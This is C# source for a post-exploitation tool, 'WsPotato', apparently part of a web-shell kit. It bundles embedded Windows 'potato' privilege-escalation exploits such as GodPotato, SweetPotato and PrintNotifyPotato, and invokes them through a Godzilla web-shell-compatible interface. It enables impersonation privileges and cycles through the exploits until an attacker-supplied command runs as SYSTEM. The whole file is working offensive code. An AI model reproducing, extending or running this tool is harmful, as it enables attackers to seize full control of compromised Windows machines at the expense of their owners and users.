// WsPotato.exe - bundled .NET potato wrapper for ws-next.
// Loads the embedded potato assemblies and invokes their Godzilla-compatible
// contract (Equals(Hashtable) + ToString()) or their CLI entry point with the
// requested command. Built by scripts/build-postex.ps1 (csc .NET Framework 4.x).
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Security.Principal;
using System.Text;

namespace WsPotato
{
    public class Program
    {
        private static readonly string[] AutoOrder = new string[] {
            "PrintNotifyPotato", "SweetPotato", "GodPotato", "SigmaPotato",
            "DeadPotato", "SharpEfsPotato", "BadPotato", "EfsPotato", "McpManagementPotato"
        };

        private static Assembly ResolveAssembly(object sender, ResolveEventArgs args)
        {
            try
            {
                string simple = new AssemblyName(args.Name).Name;
                byte[] bytes = LoadResource(simple);
                if (bytes != null)
                {
                    return Assembly.Load(bytes);
                }
            }
            catch (Exception)
            {
            }
            return null;
        }

        private static byte[] LoadResource(string name)
        {
            Assembly self = Assembly.GetExecutingAssembly();
            string[] names = self.GetManifestResourceNames();
            string target = name + ".dll";
            for (int i = 0; i < names.Length; i++)
            {
                if (string.Equals(names[i], target, StringComparison.OrdinalIgnoreCase))
                {
                    using (Stream s = self.GetManifestResourceStream(names[i]))
                    {
                        if (s == null)
                        {
                            return null;
                        }
                        using (MemoryStream ms = new MemoryStream())
                        {
                            byte[] buf = new byte[8192];
                            int n;
                            while ((n = s.Read(buf, 0, buf.Length)) > 0)
                            {
                                ms.Write(buf, 0, n);
                            }
                            return ms.ToArray();
                        }
                    }
                }
            }
            return null;
        }

        private static string ContractTypeFor(string tool)
        {
            if ("GodPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "GodPotato.Run";
            if ("DeadPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "DeadPotato.Run";
            if ("SigmaPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "SigmaPotatoNs.Run";
            if ("SharpEfsPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "SharpEfsPotatoNs.Run";
            if ("PrintNotifyPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "PrintNotifyPotato.Run";
            if ("SweetPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "SweetPotato.Run";
            if ("BadPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "BadPotato.Run";
            if ("EfsPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "EfsPotato.EfsPotato";
            if ("McpManagementPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "";
            return "";
        }

        private static string ResourceNameFor(string tool)
        {
            if ("GodPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "GodPotato";
            if ("DeadPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "DeadPotato";
            if ("SigmaPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "SigmaPotato";
            if ("SharpEfsPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "SharpEfsPotato";
            if ("PrintNotifyPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "PrintNotifyPotato";
            if ("SweetPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "SweetPotato";
            if ("BadPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "BadPotato";
            if ("EfsPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "EfsPotato";
            if ("McpManagementPotato".Equals(tool, StringComparison.OrdinalIgnoreCase)) return "McpManagementPotato";
            return "";
        }

        private static string Str(object v)
        {
            if (v == null) return "";
            byte[] b = v as byte[];
            if (b != null) return Encoding.Default.GetString(b);
            return v.ToString();
        }

        private static string RunTool(string tool, string cmd)
        {
            string resName = ResourceNameFor(tool);
            if (resName.Length == 0)
            {
                return "[!] unknown tool: " + tool + " (available: auto, GodPotato, DeadPotato, SigmaPotato, SharpEfsPotato, PrintNotifyPotato, SweetPotato, BadPotato, EfsPotato)";
            }
            byte[] bytes = LoadResource(resName);
            if (bytes == null)
            {
                return "[!] embedded assembly missing: " + resName + ".dll";
            }
            Assembly asm = Assembly.Load(bytes);
            string typeName = ContractTypeFor(tool);
            Type t = typeName.Length > 0 ? asm.GetType(typeName, false) : null;
            if (t != null)
            {
                Hashtable ht = new Hashtable();
                ht["cmd"] = Encoding.UTF8.GetBytes(cmd);
                ht["clsid"] = Encoding.UTF8.GetBytes("4991D34B-80A1-4291-83B6-3328366B9097");
                ht["pipe"] = Encoding.UTF8.GetBytes("lsarpc");
                ht["exploitMethod"] = Encoding.UTF8.GetBytes("EfsRpcOpenFileRaw");
                ht["readWait"] = Encoding.UTF8.GetBytes("5000");
                ht["sessionTable"] = new Hashtable();
                // PrintNotifyPotato's TryTakeToken dereferences shellcode when a SYSTEM token is
                // captured; a tiny 1-byte stub avoids its NRE/empty VirtualAllocEx failure path.
                ht["shellcode"] = new byte[] { 0xC3 };
                object inst = Activator.CreateInstance(t, true);
                MethodInfo eq = t.GetMethod("Equals", new Type[] { typeof(object) });
                eq.Invoke(inst, new object[] { ht });
                object ret = t.GetMethod("ToString").Invoke(inst, null);
                string text = ret == null ? "" : Str(ret);
                string extra = Str(ht["result"]);
                if (extra.Length > 0 && text.IndexOf(extra) < 0)
                {
                    text = text.Length > 0 ? (text + "\n" + extra) : extra;
                }
                return text;
            }
            MethodInfo ep = asm.EntryPoint;
            if (ep == null)
            {
                return "[!] " + tool + ": no contract type '" + typeName + "' and no entry point";
            }
            TextWriter oldOut = Console.Out;
            TextWriter oldErr = Console.Error;
            StringWriter sw = new StringWriter();
            Console.SetOut(sw);
            Console.SetError(sw);
            try
            {
                ParameterInfo[] ps = ep.GetParameters();
                string[] cargs;
                if ("McpManagementPotato".Equals(tool, StringComparison.OrdinalIgnoreCase))
                {
                    cargs = new string[] { Convert.ToBase64String(Encoding.UTF8.GetBytes(cmd)) };
                }
                else
                {
                    cargs = SplitArgs(cmd);
                }
                object[] invokeArgs = ps.Length == 0 ? null : new object[] { cargs };
                ep.Invoke(null, invokeArgs);
            }
            catch (Exception e)
            {
                sw.WriteLine("[!] " + (e.InnerException != null ? e.InnerException : e));
            }
            finally
            {
                Console.SetOut(oldOut);
                Console.SetError(oldErr);
            }
            return sw.ToString();
        }

        private static string[] SplitArgs(string cmd)
        {
            List<string> list = new List<string>();
            StringBuilder cur = new StringBuilder();
            bool inQuote = false;
            for (int i = 0; i < cmd.Length; i++)
            {
                char c = cmd[i];
                if (c == '"')
                {
                    inQuote = !inQuote;
                }
                else if (char.IsWhiteSpace(c) && !inQuote)
                {
                    if (cur.Length > 0)
                    {
                        list.Add(cur.ToString());
                        cur.Length = 0;
                    }
                }
                else
                {
                    cur.Append(c);
                }
            }
            if (cur.Length > 0) list.Add(cur.ToString());
            return list.ToArray();
        }

        private static bool LooksFailed(string text)
        {
            if (string.IsNullOrEmpty(text) || text.Trim().Length == 0) return true;
            string low = text.ToLowerInvariant();
            if (low.Contains("[!]")) return true;
            string[] bad = new string[] {
                "not held", "not found", "failed", "failure", "exception", "denied",
                "拒绝访问", "异常", "失败", "无输出", "不可用", "未拦截", "not support",
                "cannot ", "cannot.", "cancelled", "timeout"
            };
            for (int i = 0; i < bad.Length; i++)
            {
                if (low.Contains(bad[i])) return true;
            }
            return false;
        }

        private static bool IsSystem()
        {
            try
            {
                return WindowsIdentity.GetCurrent().IsSystem;
            }
            catch (Exception)
            {
                return false;
            }
        }

        [System.Runtime.InteropServices.StructLayout(System.Runtime.InteropServices.LayoutKind.Sequential, Pack = 1)]
        private struct TP
        {
            public uint Count;
            public uint LuidLow;
            public int LuidHigh;
            public uint Attributes;
        }

        [System.Runtime.InteropServices.DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool OpenProcessToken(IntPtr h, uint access, out IntPtr tok);
        [System.Runtime.InteropServices.DllImport("advapi32.dll", CharSet = System.Runtime.InteropServices.CharSet.Ansi, SetLastError = true)]
        private static extern bool LookupPrivilegeValueA(string sys, string name, out long luid);
        [System.Runtime.InteropServices.DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool AdjustTokenPrivileges(IntPtr tok, bool disableAll, ref TP st, int len, IntPtr prev, IntPtr retLen);
        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentProcess();
        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        private static extern bool CloseHandle(IntPtr h);

        private static bool EnablePriv(string name)
        {
            IntPtr tok = IntPtr.Zero;
            try
            {
                if (!OpenProcessToken(GetCurrentProcess(), 0x28, out tok) || tok == IntPtr.Zero) return false;
                long luid;
                if (!LookupPrivilegeValueA(null, name, out luid)) return false;
                TP tp = new TP();
                tp.Count = 1;
                tp.LuidLow = (uint)(luid & 0xffffffffL);
                tp.LuidHigh = (int)(luid >> 32);
                tp.Attributes = 2;
                bool ok = AdjustTokenPrivileges(tok, false, ref tp, 16, IntPtr.Zero, IntPtr.Zero);
                int err = System.Runtime.InteropServices.Marshal.GetLastWin32Error();
                return ok && err == 0;
            }
            catch (Exception) { return false; }
            finally { if (tok != IntPtr.Zero) try { CloseHandle(tok); } catch (Exception) { } }
        }

        private static bool HasPotatoPrivilege()
        {
            if (IsSystem()) return true;
            return EnablePriv("SeImpersonatePrivilege") || EnablePriv("SeAssignPrimaryTokenPrivilege");
        }

        private static string RunDirect(string cmd)
        {
            try
            {
                ProcessStartInfo si = new ProcessStartInfo("cmd.exe", "/c " + cmd);
                si.UseShellExecute = false;
                si.CreateNoWindow = true;
                si.RedirectStandardOutput = true;
                si.RedirectStandardError = true;
                using (Process p = Process.Start(si))
                {
                    string stdout = p.StandardOutput.ReadToEnd();
                    string stderr = p.StandardError.ReadToEnd();
                    p.WaitForExit();
                    string text = stdout;
                    if (stderr.Trim().Length > 0)
                    {
                        text = text.Length > 0 ? (text.TrimEnd() + "\n" + stderr) : stderr;
                    }
                    return text;
                }
            }
            catch (Exception e)
            {
                return "[!] direct exec failed: " + e.Message;
            }
        }

        public static int Main(string[] args)
        {
            try
            {
                Console.OutputEncoding = Encoding.UTF8;
            }
            catch (Exception)
            {
            }
            AppDomain.CurrentDomain.AssemblyResolve += ResolveAssembly;
            if (args == null || args.Length < 2)
            {
                Console.WriteLine("usage: WsPotato.exe <tool|auto> <base64(cmd)>");
                return 2;
            }
            string tool = args[0].Trim();
            string cmd;
            try
            {
                cmd = Encoding.UTF8.GetString(Convert.FromBase64String(args[1].Trim()));
            }
            catch (Exception)
            {
                cmd = args[1];
            }
            if (cmd.Trim().Length == 0)
            {
                cmd = "cmd /c whoami";
            }
            if (IsSystem())
            {
                Console.Write(RunDirect(cmd));
                return 0;
            }
            if (!HasPotatoPrivilege())
            {
                Console.Write("[!] 当前进程既非 SYSTEM 也没有 SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege（普通用户权限无法 Potato 提权）\r\n");
                return 3;
            }
            List<string> tools = new List<string>();
            bool auto = tool.Equals("auto", StringComparison.OrdinalIgnoreCase);
            if (auto)
            {
                tools.AddRange(AutoOrder);
            }
            else
            {
                tools.Add(tool);
            }
            StringBuilder all = new StringBuilder();
            for (int i = 0; i < tools.Count; i++)
            {
                string outText;
                try
                {
                    outText = RunTool(tools[i], cmd);
                }
                catch (Exception e)
                {
                    outText = "[!] " + tools[i] + " exception: " + (e.InnerException != null ? e.InnerException : e);
                }
                if (outText == null) outText = "";
                if (auto)
                {
                    all.AppendLine("==== " + tools[i] + " ====");
                }
                all.AppendLine(outText.TrimEnd());
                if (auto && !LooksFailed(outText))
                {
                    break;
                }
            }
            Console.Write(all.ToString());
            return 0;
        }
    }
}
